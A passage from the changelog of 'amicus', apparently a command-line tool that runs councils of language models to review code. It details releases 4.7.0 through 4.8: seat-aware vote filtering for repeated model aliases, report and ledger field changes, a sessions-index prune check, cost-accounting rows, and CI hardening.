  an alias change tier — in BOTH directions.** Before this release the filter compared council
  aliases, so on `--models deepseek,deepseek,gpt` the *second* deepseek seat's vote was discarded
  along with the raiser's own: a finding with one genuine corroborating peer reported as the
  no-signal tier. The filter now compares seat ids when a vote and its finding both carry one, and
  falls back to comparing aliases when either does not — or, when the finding names no raiser at
  all, to keeping every **named** judge (see the raiser-less fix under **Fixed**). This is a
  behaviour change by design, and
  it is not a one-way improvement — measured on `['deepseek','deepseek','gpt']`, a finding raised
  by `deepseek#1`:

  | scenario | before | after |
  |---|---|---|
  | twin agrees, gpt agrees | `a1/d0` Confirmed (thin) | `a2/d0` Confirmed (**solid**) |
  | twin agrees, gpt silent | `a0/d0` **Singleton** (thin) | `a1/d0` **Confirmed** (thin) |
  | twin agrees, gpt disputes | `a0/d1` Contested (thin) | `a1/d1` Contested (**solid**) |
  | twin votes neutral, gpt silent | `a0/d0/n0` Singleton | `a0/d0/`**`n1`** Singleton (tier unchanged) |
  | twin **disputes**, gpt agrees | `a1/d0` **Confirmed** (thin) | `a1/d1` **Contested** (solid) |
  | twin **disputes**, gpt disputes | `a0/d1` **Contested** (thin) | `a0/d2` **Disputed** (solid) |

  The ceiling case is `--models deepseek,deepseek,deepseek`, where every seat shares one alias: the
  whole cross-review used to be discarded — every finding `Singleton`, `{a:0,d:0,n:0}`, `thin`,
  ledger `confirmRate` **0** — and now reads `Confirmed`, `solid`, ledger `confirmRate` **1**.
  ⚠️ **The demotions have a permanent cost.** `Disputed` is the numerator of the ledger's
  `factErrorRate`, which feeds `lifetimeFactErrorRate` in `amicus council stats`; the ledger is
  append-only and is never migrated, so a twin's dispute that newly demotes a finding writes a
  reliability penalty that stays. Benches whose aliases are all distinct are **unaffected** — every
  seat id there is its own alias, so the seat compare and the alias compare give the same answer.
  One deliberate non-fix, disclosed rather than hidden: on hand-assembled input where a vote's
  alias differs from the raiser's but its *seat id* equals the raiser's seat, the vote used to
  count as a peer and no longer does. The engine cannot produce that shape (a seat's id always
  belongs to its own alias), so only hand-written tally input can hit it.
- **⚠️ The seat-aware peer filter changes what is paid for, and can flip a run's exit code with no
  legs launched.** The debate round runs when there is anything `Contested` or `Disputed`, and the
  filter moves findings **into and out of** that set. On a bench that repeats an alias a run can
  therefore now launch a debate round it previously skipped entirely — a defense solo per raising
  seat, a re-vote leg per disputing seat, and up to two bounded repairs, so **2–4 billed legs on a
  run that previously paid nothing**. It can also move findings *out* and skip a round the previous
  release ran. And on a run whose `--max-cost` ceiling is already spent, having something worth
  debating is itself the trigger for the `debate-degraded` channel: the run writes a `degrades[]`
  entry into `verdict.json` and a "What was lost" line into the report and **exits 2 where it
  previously exited 0 silently** — without launching anything. Distinct-alias benches are
  unaffected.
- **⚠️ The GitHub Action promotes twin-corroborated findings to inline PR annotations.**
  `council-review.yml` selects `tier == "Confirmed"` for its check-run annotations and for the
  top-level `### Confirmed findings` section of the PR comment, while `Singleton` findings stay
  inside a collapsed `<details>`. A finding corroborated only by its own twin now clears that bar,
  so it moves from the collapsed list to a top-level section **plus an inline annotation on the
  diff** — the most externally visible surface amicus has. The job's pass/fail gate is
  `fail_on`/`overallVerdict` and it already tolerates exit 2, so the degrade above does not by
  itself fail the check.
- **New `findings[].sameModelCorroboration` flag on `tally.json` and `verdict.json` — and it is
  wrong in two directions.** Emitted (`true` only, never `false`) when, after the seat-aware
  exclusion, at least one *agreeing* peer shares the raiser's alias: the corroboration is real but
  came from another seat of the same model, so it is not independent. ⚠️ The comparison is on the
  **alias**, so it **misses** `--models gpt-5,openai/gpt-5` — genuinely one model under two aliases,
  which votes carry no resolved-executable id to detect — and it **fires falsely on a split
  alias**, one alias whose two seats happened to resolve to different executables. That second case
  is exactly the bench the reliability-ledger fix at the top of this section was rewritten for, and
  it is the more harmful direction: it tells a reader to discount a genuinely independent
  cross-executable corroboration. The two documents of a single run therefore use **different
  notions of "the same model"** — the ledger keys on `(alias, resolved executable)`, this stamp on
  the alias alone. That is stated here rather than papered over; treat the stamp as "worth a second
  look", never as proof.
- **The adjudication matrix is keyed by seat — which fixes a silent data loss.** In `council report`
  (Markdown and HTML) and in the Council Workspace, a bench that repeats an alias now gets one
  column per **seat**, titled `deepseek#1` / `deepseek#2`, the Raiser cell names the raising seat,
  and the `*` marks that seat's column only. The old alias key was **last-wins**: the second seat's
  vote overwrote the first's, so a finding whose `basis` was `a0/d1` could render as two
  agreements, both starred — a real dispute erased from the artifact. The rendered row and the
  finding's `basis` now agree. **Unique-alias benches are byte-identical**: without a `seats` table
  (or with a malformed one) the **matrix** falls back to alias space whole. That is a statement
  about this change only — the `UNATTRIBUTED` column below moves some alias-space documents on its
  own terms. ⚠️ **That fence is the matrix's, not the whole document's, and
  "assembled by hand" is where it stops holding.** The street-cred table labels each row from
  `streetCred[].seat` when the row carries one — a predicate independent of `seats` — so a verdict
  carrying seated `streetCred[]` rows beside an absent *or* malformed `seats` renders
  `deepseek#1`/`deepseek#2` there while the matrix still reads `deepseek` twice. Measured on three
  shapes (absent, non-array, array-of-strings), not reasoned from the code. In-process the two
  fields are produced from the same twin bench and travel together; the split is reachable on a
  hand-assembled or externally-supplied record, which `verdict.js :: buildVerdict`'s own docblock
  names and which `amicus_verdict`'s `record: z.record(z.any())` accepts. A verdict written before
  v4.8 carries no `streetCred[].seat` at all and is unaffected. The renderer change that opened this
  is the street-cred labelling note at the top of this section.
  **Blind mode still never shows a seat id** — a
  seat id contains its alias — so both twins collapse to `Review A` there exactly as before.
- **A vote the matrix cannot attribute now renders in an `UNATTRIBUTED` column instead of vanishing.**
  In `council report` (Markdown and HTML) and in the Council Workspace, the vote→column join now
  **refuses** a key that identifies nothing — an empty string, a missing or non-string `judge`, or a
  seat id or alias naming no column on the bench — and folds every such vote into one extra column,
  headed `UNATTRIBUTED` and placed last among the judge columns. The case this was written for: a
  judge whose Stage-2 leg never bound to its seat emits no `adjudications[].seat`, so in seat space
  its vote keys to a bare alias no column reads. It used to count in `basis` and render nowhere —
  the artifact and the score disagreed. It now counts in `basis` **and** renders. **`basis` is
  unchanged either way**: this is a rendering fix, not a scoring one. The column is **conditional**
  — it appears only on a document that actually has a vote to fold, so a document in which every
  vote is attributable grows no column and never an empty one. ⚠️ **That last claim is scoped to
  this change, not to the release**: the seat re-key described above is a separate, earlier change
  in this same release and moves such documents on its own terms. All folded votes on one finding share the one cell, last-wins — the column records
  one fact about the document rather than one per voter; a seat id is what tells them apart, and
  supplying one is a producer-side fix. ⚠️ **Read the header as “no column on this bench”, not
  “nobody knows who voted”** — the rule is about the column, not the voter. On a `--claude-review`
  run the report keeps the reserved `claude` seat off its bench while the Workspace matrix keeps it,
  so a hand-authored `judge: "claude"` vote folds in the report and lands in the `claude` column in
  the Workspace; no engine run emits one, and reconciling the two rosters is deliberately out of
  scope for this change. ⚠️ Not to be
  confused with `findings[].unattributedPeerDrops`, listed earlier in this release, which counts
  votes the **peer filter** excluded from `basis` on the raiser side and which is deliberately left
  excluded — the drop is announced rather than counted, because nothing in the document can tell a
  real twin's signal from the raiser's own. Different mechanism, different document, opposite effect
  on `basis`.
- **`amicus_council_tally` (MCP) no longer strips the seat keys.** Its input schema now accepts
  `meta.seats`, `findings[].raiserSeat` and `adjudications[].seat`; previously zod silently dropped
  all three, which would have left the MCP tool permanently on the pre-fix peer-filter behaviour
  while `amicus council tally` — a raw JSON parse with no schema — got the fix. All three are
  declared permissively (validate the envelope, let the tally engine arbitrate shape), so **for
  these three keys** anything the CLI accepts the MCP path accepts too, including `null`. That is
  not true of the path as a whole: `adjudications[].verdict`, for one, is a closed `z.enum` on MCP
  and unconstrained on the CLI. ⚠️ `location` and `claim` now reach `tally.json` on this path (see
  **Fixed**, above) but are still not forwarded into `verdict.json` — a separate, filed change.
- **Two fields shipped earlier in this release stop being emitted on two bench shapes.**
  `findings[].raiserSeat` and `adjudications[].seat` were compared against the *leg's* model input
  rather than against the seat's own alias, so they were emitted on two benches with no repeated
  alias at all: a bench carrying a whitespace-padded member, and a bench whose leg
  reported no model input (where the comparison saw the resolved executable id instead).
  ⚠️ **Only one of the two shapes is still reachable.** A `--council` preset can no longer put
  padding on a bench alias — `config.js :: classifyCouncilMembers` trims each member first (see
  *"A `--council` preset member with stray whitespace now runs"* at the top of this section).
  ⚠️ **Nor can anything else, traced to the end.** `src/mcp-council-bench.js :: resolveBenchInput`
  does return `input.models` untrimmed, but that is one hop, not the route: its single consumer
  always spawns the CLI child with `--models bench.join(',')`, and the child re-parses through
  `cli-council-run-bench.js :: parseList`, which trims — and `runCouncil` is not exported from
  `src/index.js`. **The surviving shape is the OTHER one**: a leg that reports no model input,
  where the comparison sees the resolved executable id. That half is live, which is why the rule and
  the fix below are unchanged. In both
  cases the emitted value was byte-equal to the alias, carried no information, and — until now —
  had no seat table able to resolve it. All four seat-emitting producers now share one rule: emit
  when the seat's id differs from **its own alias**. This is a visible change to two fields, and it
  is a correction.
- **Street cred is seat-keyed, end to end.** On a bench that repeats an alias, `streetCred[]` now
  emits **one row per seat** instead of one collapsed row per alias, each carrying the new
  `streetCred[].seat` field (the seat id, emitted only when it differs from the row's own alias).
  `rankings[]` gained the matching `seat` and `orderSeats` fields — a judge's own seat id, and a
  seat-valued parallel of `order` — on the same emit-when-**different** terms, so a bench with no
  repeated alias carries neither and its documents stay byte-identical to before. `peersOnly`'s
  self-exclusion is now seat-conditional too: when a row and a judge both carry a seat id the engine
  compares seats, so a twin's *other* seat now counts as a real peer instead of being excluded as
  "the same model reviewing itself." See `council.md`'s tally-record schema for the full
  field-by-field notes. ⚠️ Disclosed side effect, filed not fixed: the same release's ledger-join
  change means a chair-synthesis leg's own conformance can fall out of the reliability ledger
  entirely on a mixed bench/chair group — see the merged-rows entry above.
  ⚠️ **This is a visible change to `streetCred[]` row order, and it is a correction.** Fixing the
  row-count defect described under Fixed, above, also moves row order on a repeated alias that is
  **not adjacent** in `meta.models` — `--models a,b,a`, which `seats.js :: buildSeats` assigns
  `a#1`/`b`/`a#2` without complaint, an ordinary three-seat bench, no rejection. `credSeats` now
  pushes one row per `models` occurrence at that occurrence's own index, so the order is
  `["a#1","b","a#2"]` where it previously read `["a#1","a#2","b"]` — the old order grouped a
  repeated alias's rows at its *first* occurrence, an accident of the pre-fix expand-then-skip loop,
  never a documented property. The new order already agrees with `meta.seats`, whose own `.position`
  field is in `meta.models` order by construction (`seats.js :: buildSeats` is `aliases.map(...)`
  over the bench). This reaches `tally.json`, `verdict.json` (`verdict.js :: buildVerdict`) and both
  report renderers' street-cred tables (`report-md.js :: renderMd`, `report-html.js :: renderHtml`).
  Fuzzed over 2178 engine-shaped cases (a repeated alias, adjacent or not, over every bench
  `buildSeats` accepts without complaint): 1368 divergences from the old order, **all order-only —
  zero content divergences, zero length-invariant violations**. Every fixture in the tree before this
  fix kept a repeated alias adjacent, where the two orders coincide, which is why nothing caught it
  earlier. Content is identical either way; only row order moves, and only on a non-adjacent repeat —
  a bench with no repeated alias, or one whose repeat is adjacent, is byte-for-byte unaffected.
- **What seat identity does NOT cover after this release.** Four things, stated so they are not
  discovered:
  - **The raw `lens` text is not recoverable from the tally artifacts on a bench that does not
    repeat an alias**, because `meta.seats` — which carries it — is emitted only when one does.
    `runStats[].role` keeps the slug (`lens:cost`), not the text you passed. The seat *ordinal* is
    recoverable on any bench: `meta.models` is the bench in seat order, so an alias's k-th
    occurrence is its k-th seat.
  - **Two peer-split seat shapes stay open**: the raiser's own Stage-1 leg orphaning, and a peer
    twin's leg orphaning. In each, the finding carries a seat id and the vote does not (or the
    reverse), so the seats cannot decide and the alias compare excludes the vote. It is excluded and
    **announced** in `findings[].unattributedPeerDrops` rather than counted — read that count as "up
    to N votes of peer signal may be missing here", never as "N are".
  - **The Council Workspace's street-cred table is still labelled from the alias**, so on a twin
    bench it and `council report` disagree there (see the street-cred labelling note at the top of
    this section).
  - **The Workspace's dead-seat rows are still alias-keyed on the critic path**, and
    `verdict.json`'s `seatLoss.deadBenchSeats` still does not name a `seat-unbound` loss (both
    detailed at their own entries above).
- Live council-run leg rows now carry the leg's seat id (`alias#N`) when the bench repeats an
  alias, threaded from the Stage-1 roster through the fanout transport to `metadata.json` and back
  out via the composed live doc. On a unique-alias bench nothing is written — `metadata.json` is
  unchanged — and every live leg row reports an explicit `seat: null`. Threaded only from Stage 1's
  initial launch; chair, **Stage 2**, debate, repair, and the Stage-1 retry wave (a separate launch
  site, `run-retry.js`) all launch without a roster and are unchanged — a retried twin's and a
  cross-review judge's live rows still report `seat: null`. Filed, not fixed here.

### Internal

- **The roster pad/bind/drop-placeholder core now lives in one place.** Three call sites
  — the Stage-1 retry wave, the Stage-2 judge wave and the debate re-vote wave — each carried a
  near-verbatim copy of the same eleven lines: pad every unidentified roster slot with a
  position-stable placeholder carrying a unique synthetic id, bind, then drop the placeholder
  binds so nothing is guessed. That block is now
  `stage1-bind.js :: bindPaddedWave(waveId, rosterSource, aliasAt, legs)`, and each site keeps
  only its own orphan/missing tail, which genuinely differs (one returns orphans to its caller,
  one notes them and walks the unbound seats, one has no tail at all).
  **Zero behaviour change**: no output, artifact, exit code, degrade note or `runStats` row moves.
  The safety property this code exists for is unchanged and better pinned: placeholder ids stay
  unique and placeholder binds never reach a seat map, a CONJUNCTION whose failure silently
  loses a retried leg’s billed usage. Breaking the drop-filter now fails **19 tests across four
  suites**, where the same edit reached **14 across three** before the consolidation.

- **Added a regression test asserting that `parseModelsList` preserves duplicate aliases.** One
  re-vote leg per disputing seat depends on `--models gpt,deepseek,deepseek` producing three legs,
  not two after deduplication; the invariant already held but nothing named it. `parseModelsList`
  is now pinned directly and the downstream `validateFanoutModels` step is covered by its own test;
  leg construction inside `runFanout` remains unpinned, so a dedupe introduced there would still be
  silent. `parseModelsList` itself is byte-unchanged — this is a test plus an invariant comment, not
  a behaviour change.

- **Five further module extractions.** `seat-space.js` (out of `artifact-names.js`),
  `report-md.js :: renderMd` (out of `report.js`), `run-stats-entry.js :: buildRunStatsEntry`, the
  `run-retry` split, and a set of helper moves each relocated existing code to keep modules under
  the repo's size gate. The moves themselves change no output, artifact or exit code; where a
  behaviour change shipped in the same PR as a move, it is listed under **Changed** or **Fixed**
  above.

### Added

- **`doctor` gains a `sessions-index-prune` check; `--fix` removes stale `sessions-index.json`
  rows.** `recordSession` records a `taskId -> project` entry on session start and nothing ever
  removed one, so a deleted, renamed or moved project's rows outlived it forever, and every
  session start paid to read/parse/mutate/stringify/write the *whole* file regardless. The new
  check lists entries whose project path no longer resolves to a directory, reports both the stale
  count and the distinct-project count (many task ids can share one project) when it announces work
  to be done, and `--fix` prunes them atomically through the same write primitive `recordSession`
  itself uses — a temp file plus a rename — reusing the announce-then-fix shape its
  `sessions-index-tmp` sibling already established for that file's orphaned temp siblings.
  Liveness only, never age: a five-year-old entry for a project that still exists is left alone; a
  one-day-old entry for a deleted one is not. Among *error* conditions, only a confirmed-gone
  `ENOENT`/`ENOTDIR` counts as stale — a permissions error or any other unreadable-but-maybe-there
  condition leaves an entry alone rather than risk deleting a live lookup target. (A path that
  resolves to a plain file, and an entry with no usable project value at all, are also stale — no
  error is involved in either.) ⚠️ This closes the structural growth gap,
  not a specific steady-state size: most of the index size first measured against this defect was
  test residue from an already-sealed `/tmp` hermeticity leak, not something this check alone was
  ever going to shrink back to zero.
  ⚠️ **A failure to determine is reported as a failure, not as a clean bill of health.** A
  pre-ship review found that the check's catch-alls swallowed every exception — including a
  programming error — making a crash indistinguishable from *"nothing to prune"*.
  It now surfaces `status:'error'` through `doctor`'s existing `guard()` vocabulary rather
  than returning a false all-clear, and still never throws into `doctor`. A correct-but-SILENT
  degrade fails this project's bar as hard as a crash.
  ⚠️ **KNOWN, documented at the write site, and deliberately NOT fixed here — a pre-existing
  read-modify-write race.** `--fix` reads the index, drops the stale ids and rewrites the whole
  file, so a session started inside that window can lose its entry. `recordSession` performs
  the *identical* unlocked read-modify-write, so two concurrent session starts already clobber
  each other: the prune **inherits** the index's existing concurrency model rather than
  introducing it. The window was narrowed to the in-memory filter loop — the write target is now
  resolved before the read — and prune deletes only the ids it was handed.
  ⚠️ **The race is TWO-SIDED, so locking only this side would be theater.** Closing it properly
  means locking `recordSession` too, and that lock — like the `statSync`-per-entry cost of the
  "prune on write" alternative — is exactly the per-session-start cost this doctor-check design was
  chosen to avoid. `--fix` and `recordSession` both perform the identical unlocked
  read-modify-write on the same file today, independent of this change; nothing here makes that
  worse. `src/utils/session-lock.js` already provides atomic PID/staleness lock-file primitives
  (used today for per-session-dir start, resume and continue, not for this file) and is the natural
  home for a future `sessions-index.json` lock or compare-and-swap — but it is **not** wired in
  here; that remains its own change.

- **New default model alias: `inkling`** (`openrouter/thinkingmachines/inkling`), bringing the
  shipped alias table to 21. It resolves for `--models`, `--council` presets, `amicus models` and
  the setup wizard's alias list like any other default. Pinned to the flagship rather than
  `inkling-small`, and deliberately not to the `:batch` variant — deferred completion is wrong for
  an interactive council leg. No existing alias changed.

### CI

- **`actionlint` is now fetched as a SHA256-verified release asset instead of piped through the
  upstream installer script**, with the version and digest pinned as a single source of truth and a
  test that fails the build when any other mention of the version contradicts the pin.
  Supply-chain hardening of a CI-only download; nothing in the published package changes.
- **The council-review workflow's default bench now names models that actually resolve on a
  runner.** A CI runner has no user config, so a bench entry that only exists as a local alias
  resolved to nothing there — which is why `inkling` joins the shipped alias table above.
- **A cross-file citation gate** (`scripts/check-citations.js`, wired into pre-commit and CI)
  checks that a `file.js :: symbol` or `file:line` reference in a comment or doc still resolves to
  what it names, so the citation rot this release repeatedly hit is caught at commit time.
- **The pre-commit gates read the git index, not the working tree**, so a partially-staged commit
  is checked as it will land rather than as it looks on disk.

## [4.7.1] - 2026-08-09

### Changed

- **`continue`, `resume`, and `--retry-failed` now inherit the parent session's/wave's tag,
  instead of dropping it.** `amicus list` now shows a TAG for continuations (they no longer group
  under `(unattributed)` for `--group-by tag`), and `--tag` is now **rejected** on `continue` and
  `resume` — the tag can only come from the parent, it cannot be overridden. This deletes a
  documented limitation, not a bug: `docs/usage.md` carried a paragraph headed "Known limitation: a
  tag is not inherited", and v4.7.0's own release notes called the gap "future work, not
  oversights." That limitation is now gone.
- **`opencode-ai` and `@opencode-ai/sdk` are pinned to exactly `1.18.15`** (previously `^1.2.20` /
  `^1.1.36`). Dev and CI now run on the same engine version end users resolve, so this is the
  first release whose test suite actually ran against the engine users get. Honest scope: the pin
  makes the *resolved* engine a pure function of the amicus version — it does nothing for a user
  whose installed amicus version hasn't moved, and it does not force any existing npx cache to
  re-resolve (that mechanism was investigated for #133 and found not to exist).

### Fixed

- **The no-output backstop message now reports what it observed, not what it guessed.** The old
  three-line message asserted "likely a listed-but-not-serving model or a dead endpoint" with no
  evidence behind it; it now names only what the deadline mechanism actually saw, and names
  `AMICUS_NO_OUTPUT_BACKSTOP_MS` as the live governing window only when it is one, calling it out
  as an overridden default otherwise.
- **The no-output backstop window now doubles on a Stage-1 retry, clamped to the leg timeout, so
  retries can now heal a class of no-output failure that previously required a manual rerun.**
  This is not a fix for the backstop class itself — only Stage-1 bench/critic/lens units retry;
  judges, chair, chair-repair, and debate legs do not, and can still hit the backstop with no
  automatic recovery.
- **`doctor` now reports engine version skew between installs instead of only grading on
  presence.** A stale npx-cached copy of `opencode-ai` next to a newer global install now surfaces
  as a WARN.
- **`npm root -g` now resolves on Windows** (it previously threw `ENOENT`/`EINVAL`, making the
  global amicus install invisible to `doctor`). This also un-blinds `doctor --fix`'s donor
  selection, which depends on seeing that global install to pick a healthy engine to copy from.
- **`npm test` no longer fails intermittently with `ENOENT: … src\__sizecheck_tmp__.js`.**
  `tests/scripts/check-file-sizes.test.js` writes a real `src/__sizecheck_tmp__.js` and unlinks it a
  few milliseconds later. It cannot move that fixture to a tmpdir: `checkAllTracked()` filters its
  input through the anchored `src/**/*.js` include glob and only then resolves against
  `process.cwd()`, so a tmpdir path is dropped before the read and the test would assert on an empty
  violation list. Three suites walk `src/` in parallel jest workers, and a directory listing taken
  while that file existed followed by a read issued after the unlink threw ENOENT — killing
  `no-phantom-dependencies.test.js` during collection ("Test suite failed to run") on roughly 1 full
  run in 2, with `cli-template-args.test.js` and `council/degrade-invariant.test.js` exposed
  identically (both confirmed failing under a reproduction that widens the collision window). All
  three now read through the new `tests/helpers/read-if-present.js`, which skips a file that vanished
  mid-walk and still throws on any non-ENOENT failure, so an unreadable source file stays loud.
  Pre-existing — reproduces at 0fe6128, unrelated to the graphify integration.

### Internal

- **`finalizeSpendForReopen` extracted to `src/sidecar/reopen-spend.js`**, out of
  `sidecar/continue.js`, to keep that file under the 300-line gate; `resume.js` was already
  reaching across into `continue.js` for it, so the shared home is the honest one.
- **Deleted three unreachable helpers from `scripts/validate-docs.js`** (dead code with no call
  site remaining after earlier `--check` work landed).
- **Three doc/marker-freshness gates, all jest-enforced — one genuinely new, two hardened.**
  `tests/docs-command-coverage.test.js` and the anchor-link gate
  (`tests/docs-council-toc-anchors.test.js`) both already existed and already ran in CI; this
  branch hardens them (the former now derives its command list from `bin/amicus.js`'s switch
  instead of hardcoding five entries, the latter generalizes from one file to sixteen). Only the
  CLAUDE.md AUTO-marker/cross-link freshness gate in this changelog entry's own commit is genuinely
  new — `generate-docs --check` had never run in CI before — so a stale `CLAUDE.md` can no longer
  pass CI silently.

## [4.7.0] - 2026-08-08

**"The count is the count."** Every number Amicus shows you is the number — what a council cost,
which legs ran, and which model earned the credit. Shipped across ten `v4.7-*` PRs — PR0
(extractions) through PR7, plus the PR3 riders and a closing documentation pass: the `runStats`
completeness half of CA-4, the GOA-7 ledger prerequisite, F8 session/wave tagging with `--search`,
and four correction sweeps.

### CI

- **The macOS/node-24 unit leg's `--workerIdleMemoryLimit` drops from 1GB to 512MB.** That leg
  segfaulted a jest worker again on 2026-08-07 (PR #126) — killing
  `tests/utils/gateway-route-audit.test.js` while 6791 tests passed and 0 failed, with a green
  rerun — which was the first such hit *with* the 1GB ceiling in force, so 1GB does not bound the
  growth on this runner. Halving recycles a worker sooner, at a small wall-clock cost on a leg
  already mid-pack (~3m59s vs ubuntu's ~3m58s). Three pins in
  `tests/scripts/ci-workflow.test.js` now guard the mitigation, which previously had none: it
  produces no assertion failure when it works and none when it is deleted, so nothing else in the
  repo would notice its loss. If a fifth hit lands at 512MB, the next lever is `--maxWorkers` on
  that leg — fewer concurrent heaps — not a smaller idle ceiling.

### Added

- **`runStats` gains a row for every paid launch, not just one per requested seat** (v4.7 CA-4,
  the row-per-launch design — closes the chair-cost accounting gap). Three new roles cover legs
  that were billed but never rowed: `chair-attempt` (a failed ch1–ch3 chair launch), `repair`
  (a Stage-1 `-p`, Stage-2 `-q`, chair-ch4, or debate-born `-d<N>r`/`-rv-…r` solo — a failed
  defense or re-vote repair), and `superseded` (a first leg a later attempt replaced — an SL-2
  retry or a debate repair); `wasChair` is always `false` on these. Every dead seat/critic/lens
  with no recovery, and a chair walk that gives up entirely, now get an honest primary error row
  too, extending the #83 judge treatment to every seat.
- **`runStats[].waveId`** (emit-only-when-set): every row backed by a real billed leg now names
  the exact wave/leg it came from; e.g. the synthetic `claude` row, a give-up chair's error row,
  and a leg-less dead-seat/critic/lens primary error row (the two SL-2 retry note-classes that
  never produced a real leg for the seat at all) carry none.
- **The run-cost bijection invariant suite** (`tests/council/run-cost-bijection.test.js`): every
  terminal run now proves Σ(`runStats` legged-row usage) equals `run.json`'s `usage` block —
  cost, and the reported/estimated/unpriced/subtreeUnknown leg counts — across clean, repair,
  chair-walk-failure, debate-repair, retry-healed, and retry-failed scenarios.
- **`runStats[].resolvedModel`** (v4.7 GOA-7, emit-only-when-set): every row built from a served
  leg now records the executable id that actually served (post-fallback-substitution), never the
  alias; carried verbatim through `tally.json`/`verdict.json` and onto `council-ledger.jsonl` rows.
- **`council stats` rows gain `aliases[]`** (every alias observed for the group, most recent
  first — `aliases[0]` is the launch-preferred name) **and a `legacy` mark** on groups whose rows
  all lack `resolvedModel`; the human table sizes the model column to the longest key (16-char
  floor) and marks `legacy` in the notes column beside `low-N`.
- **`--tag <t>` on `start`/`fanout`/`council run`** (CLI + MCP, v4.7 F8 D13): labels a session
  for `list`/`--search`/`spend --group-by tag`. Reject-style validation
  (`^[A-Za-z0-9_-]{1,64}$`) — an invalid tag fails fast rather than being silently truncated or
  charset-stripped the way `sanitizeCouncilName` cleans, since a stored tag is a search key.
  Stored absent-not-null on `metadata.json`/`wave.json`/`run.json` and every result doc; the MCP
  shared-server's in-process start path stamps it too. `--tag` is rejected alongside
  `--retry-failed` (`BAD_ARGS`).
  Council sub-waves (Stage-1, critic/lens solos, Stage-2, chair, debate) all carry the run's tag
  on their own wave metadata. Riders: `continue`/`resume` don't yet inherit the parent session's
  tag (their rows group under `(unattributed)` for `--group-by tag`), and `--retry-failed` doesn't
  yet inherit the original wave's tag either — both are future work, not oversights.
- **`amicus list --search <q>` / MCP `amicus_list {search}`** (F8 D15, errata E-PR3-5):
  case-insensitive substring filter over `id`, `tag`, and briefing material. Fan-out wave rows
  match against the full `briefing.md` text (falling back to the row's 200-char excerpt when
  unreadable); council-run rows match `briefing.md` written at MCP launch, or the
  post-`--- MATERIAL / BRIEFING ---` portion of `briefing-stage1.md` for CLI-launched runs; leg
  rows (spawned by a wave) match `id`/`tag` only, so a wave's briefing never surfaces once per
  leg it spawned. A bare `--search` with no value is a usage error.
- **`amicus spend --group-by tag`** (F8 D16): spend-ledger rows now carry `tag` (leg and solo
  rows alike); untagged history groups under `(unattributed)`, matching every other dimension's
  convention. `SPEND_LEDGER_SCHEMA_VERSION` stays at `1` — this is an additive field, not the kind
  of change that forced the council-ledger's `LEDGER_SCHEMA_VERSION` 1 → 2 bump above, which
  existed to segment history by resolved-model id, a different need.

### Changed

- **Tally/report/GUI cost totals now include legs that used to be silently dropped** — repairs,
  failed chair attempts, and superseded/replaced legs all get a row now. Totals read HIGHER than
  v4.6.x for an identical run, intentionally: this is the fix for the two-numbers-disagree
  symptom (`council tally`'s sum vs. `run.json`'s total quietly diverging by the omitted spend).
- **The council-ledger join is now an explicit allowlist, not a skip-set**: `seat`, `critic`,
  `lens:*`, `chair`, `claude`, `council`, `redteam`. Fail-closed by design — consumers keying
  `runStats` by model must now exclude every role outside that set, the v4.7 analogue of v4.6's
  "must exclude `role: 'judge'`" rule: a custom/free-form `role` label (e.g. a skill-authored tag)
  still renders in the tally/report artifact but no longer contributes role/wasChair/conformance
  to `amicus council stats` reliability numbers.
- **The Workspace seats panel no longer renders the three new non-seat launch rows**
  (`chair-attempt`, `repair`, `superseded`) — they still appear in the report/tally cost tables,
  just not as a seat.
- **`LEDGER_SCHEMA_VERSION` 1 → 2** (v4.7 GOA-7). Legacy-read, no migration: rows without
  `resolvedModel` (all pre-v4.7 history, plus leg-less rows whose resolution is unknowable)
  aggregate under their alias; a group is marked `legacy` only when every row in it lacks
  `resolvedModel`.
- **`council stats` groups reliability by resolved model id** (`resolvedModel || model`) instead
  of by alias alone — history splits honestly at the bump; a retargeted alias's new rows start
  a fresh `low-N` group.
- **Chair fallback promotion (`pickFallbackChair`) excludes candidates by their full name set**
  (group key + `aliases[]`) and launches the group's most-recent alias (`aliases[0]`) — a bench
  seat's resolved-keyed group can no longer be promoted as its own chair.
- **`amicus list` and the MCP `amicus_list` tool now share one enumeration**
  (`src/sidecar/read.js`, F8 D14): MCP rows gain `type`/`parentWave`/`legCount`, CLI rows gain
  `mode`, and both gain `tag`. The MCP `status` input relaxed from a 3-value enum
  (`'all' | 'running' | 'complete'`) to a free string, so `error`/`aborted`/`crashed`/
  `timed-out`/`idle-timeout` — always real statuses, previously rejected outright by MCP's schema
  even though the CLI already accepted them — now filter correctly there too. The CLI table
  gained a `TAG` column.
- Test/comment/docs sweep (v4.7 PR4, theme a): ~30 census nits dispositioned — no behavior
  changes.
- **`--out`/`-o` no longer accepts a flag-shaped value as a filename.** `--out -x` and
  `--out=-x` previously wrote a file literally named `-x` (the dash-leading value was accepted
  at face value); both forms now fail fast with `BAD_ARGS` ("-o/--out cannot start with '-':
  got '-x'") instead. `-o -x` was already rejected before this change, via a separate internal
  check — it still fails with the same code and exit status, now carrying the more accurate
  message above in place of "-o/--out requires a value".
- **`{{project}}` template variable is now path-resolved** (absolute, normalized via
  `path.resolve`), matching `{{artifact_path}}`'s existing behavior — it previously rendered the
  raw `--cwd`/`process.cwd()` string verbatim. All three `TEMPLATE_RENDER` error paths also gain a
  real, followable `hint` instead of `hint: null`.
- **MCP-launched council runs now record `run.template` provenance**, closing the one remaining
  gap after Wave 1's D1 forwarded it on fanout/start — `mcp-council-run.js`'s template path no
  longer discards `promptMeta`, so `run.json` carries `{name,hash}` the same way the CLI path
  already did.

### Fixed

- **`amicus list --all` now actually lists every project.** The flag has been documented since
  before v4.7 (`--all` / "Show all projects" in `amicus list`'s help text) but `listSidecars`
  never read it, so it silently behaved exactly like a bare `amicus list`. It now enumerates
  every project the global sessions-index knows about (an advisory navigation aid, not
  authoritative — a stale entry pointing at a missing or unreadable project is skipped, not
  surfaced as an error), deduped by canonical project identity.
- **`amicus list --search` was accepted and silently ignored.** The generic CLI arg parser took
  any `--search <value>`, but nothing downstream read it, so the flag — whose sibling convention,
  `amicus models --search`, was already a repo-wide pattern — quietly did nothing. It's now
  implemented; see Added, above.
- **`amicus fanout --quiet` was accepted and silently ignored.** `quiet` is a repo-wide known
  flag, so the command parsed and exited 0 — but `handleFanout` never forwarded it into
  `runFanout`, which printed the launch banner and per-leg lines anyway. Same
  accepted-but-ignored shape as `list --search` above.
- **`amicus pack save --version <semver>` was accepted and silently ignored — it wrote no pack at
  all.** `version` is a global boolean flag, so `parseArgs` set `args.version = true`, stranded the
  semver in positionals, and `bin/amicus.js` printed the amicus version banner *before* command
